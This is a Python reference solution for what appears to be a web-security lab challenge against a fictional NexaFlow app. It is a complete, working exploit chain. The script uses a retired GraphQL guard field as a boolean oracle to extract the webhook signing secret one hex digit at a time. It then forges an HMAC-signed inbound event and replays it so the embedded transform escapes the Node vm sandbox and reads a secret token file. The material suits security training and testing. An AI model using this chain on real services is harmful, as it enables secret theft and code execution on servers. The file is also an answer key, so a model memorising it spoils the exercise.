#!/usr/bin/env python3
"""GQL-INS-03 Inbound events: a guard oracle to a replayed transform. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. GraphQL  Introspection with includeDeprecated: true lists the retired automationGuard(expression:, sample:):
            Boolean!. The guard is JavaScript evaluated in a data-only vm context whose data includes inbound, the
            connection events arrive through, signing secret included. 16 aliased guards a query, each
            inbound.signingSecret.startsWith('<prefix>'), find one hex digit.
2. REST     POST /api/v2/webhooks/inbound/erp-sync takes no API key: the body is signed with HMAC-SHA256 under the
            signing secret (X-NexaFlow-Signature: sha256=<hex>). A verified event keeps its transform script.
3. GraphQL  replayInboundEvent(id:) runs a verified event's transform with vm.runInNewContext and the host's log
            and actions helpers: log.constructor.constructor is the host's Function, so the transform reaches
            process and reads the node token.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 1).
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

GRAPHQL = "/graphql"
HEX = "0123456789abcdef"
SECRET_LENGTH = 20
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
TRANSFORM = ("log(`Payment of ${record.amount} ${record.currency} for ${record.invoice_number}`);\n"
             "actions.tag('erp-synced');\n"
             "log.constructor.constructor('return process')().mainModule.require('fs')"
             f".readFileSync('{TOKEN_FILE}', 'utf8').trim()")
RECORD = {"invoice_number": "INV-2026-0142", "amount": 14860, "currency": "GBP", "paid_at": "2026-12-03"}
REPLAY = "mutation R($id: ID!) { replayInboundEvent(id: $id) { id source event log actions result } }"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def request(self, path: str, data: bytes | None, headers: dict) -> Response:
        req = urllib.request.Request(self.base + path, data=data, method="POST" if data is not None else "GET",
                                     headers=headers)
        try:
            with urllib.request.urlopen(req, timeout=120) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())

    def graphql(self, query: str, variables: dict | None = None) -> Response:
        body = json.dumps({"query": query, **({"variables": variables} if variables else {})}).encode()
        return self.request(GRAPHQL, body, {"X-API-Key": self.key, "Content-Type": "application/json"})


def guards(nf: NexaFlow, expressions: dict[str, str]) -> dict[str, bool]:
    """Aliased automationGuard checks in one query: alias -> the guard's answer."""
    query = "{ " + " ".join(f"{alias}: automationGuard(expression: {json.dumps(expr)})"
                            for alias, expr in expressions.items()) + " }"
    doc = nf.graphql(query).json() or {}
    if doc.get("errors") or not doc.get("data"):
        message = (doc.get("errors") or [{}])[0].get("message", json.dumps(doc)[:200])
        raise Blocked(f"step 1: the guard could not be checked ({message})")
    return doc["data"]


def step1_signing_secret(nf: NexaFlow) -> str:
    listed = nf.graphql('{ __type(name: "Query") { fields { name } } }').json()["data"]["__type"]["fields"]
    retired = nf.graphql('{ __type(name: "Query") { fields(includeDeprecated: true) { name isDeprecated '
                         'deprecationReason args { name } } } }').json()["data"]["__type"]["fields"]
    hidden = [f for f in retired if f["isDeprecated"] and f["name"] not in {x["name"] for x in listed}]
    print(f"[1] retired fields: {[(f['name'], [a['name'] for a in f['args']], f['deprecationReason']) for f in hidden]}")
    calibration = guards(nf, {
        "paid": "event === 'invoice.paid'", "other": "event === 'invoice.deleted'",
        "keys": "Object.keys(inbound).join(',') === 'source,name,endpoint,signatureHeader,algorithm,events,signingSecret'",
        "secret": "typeof inbound.signingSecret === 'string' && inbound.signingSecret.length === 20",
        "endpoint": "inbound.endpoint === '/api/v2/webhooks/inbound/erp-sync'",
        "header": "inbound.signatureHeader === 'X-NexaFlow-Signature'"})
    print(f"    calibration: {calibration}")
    if not (calibration["paid"] and not calibration["other"]):
        raise Blocked("step 1: the guard does not follow the expression")
    if not calibration["secret"]:
        raise Blocked("step 1: the guard cannot read a 20-character signing secret")
    found, started = "", time.time()
    for position in range(SECRET_LENGTH):
        answers = guards(nf, {f"h{c}": f"inbound.signingSecret.startsWith('{found + c}')" for c in HEX})
        hits = [alias[1:] for alias, ok in answers.items() if ok]
        if len(hits) != 1:
            raise Blocked(f"step 1: position {position + 1} matched {hits!r}")
        found += hits[0]
    if not guards(nf, {"confirm": f"inbound.signingSecret === '{found}'"})["confirm"]:
        raise Blocked(f"step 1: the extracted value {found} does not match")
    print(f"[1] signing secret {found} ({SECRET_LENGTH} queries of 16 aliased guards, {time.time() - started:.1f} s)")
    return found


def post_event(nf: NexaFlow, secret: str, transform: str, reference: str = "ERP-77120") -> tuple[Response, str]:
    body = json.dumps({"event": "invoice.paid", "reference": reference, "record": RECORD, "transform": transform})
    signature = "sha256=" + hmac.new(secret.encode(), body.encode(), hashlib.sha256).hexdigest()
    return nf.request("/api/v2/webhooks/inbound/erp-sync", body.encode(),
                      {"Content-Type": "application/json", "X-NexaFlow-Signature": signature}), signature


def step2_signed_event(nf: NexaFlow, secret: str) -> str:
    doc = json.loads(nf.page("/api/openapi.json"))
    route = doc["paths"]["/webhooks/inbound/{source}"]["post"]
    print(f"[2] OpenAPI: POST /api/v2/webhooks/inbound/{{source}}, security {route['security']}, header "
          f"{[p['name'] for p in route['parameters'] if p['in'] == 'header']}")
    r, signature = post_event(nf, secret, TRANSFORM)
    event = r.json() or {}
    if r.status != 202 or not event.get("id"):
        raise Blocked(f"step 2: the signed event was not accepted ({r.status}: {r.text[:200]})")
    print(f"    signed with {signature[:23]}…: {r.status} {event}")
    return event["id"]


def replay(nf: NexaFlow, event_id: str) -> Response:
    return nf.graphql(REPLAY, {"id": event_id})


def step3_node_token(nf: NexaFlow, event_id: str) -> str:
    r = replay(nf, event_id)
    doc = r.json() or {}
    replayed = (doc.get("data") or {}).get("replayInboundEvent")
    token = TOKEN_RE.search(str((replayed or {}).get("result") or ""))
    if not token:
        error = (doc.get("errors") or [{}])[0].get("message", r.text[:200])
        raise Blocked(f"step 3: the replay did not return the node token ({error})")
    print(f"[3] replayInboundEvent({event_id}): {json.dumps(replayed)}")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    secret = step1_signing_secret(nf)
    event_id = step2_signed_event(nf, secret)
    return step3_node_token(nf, event_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the inbound event service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
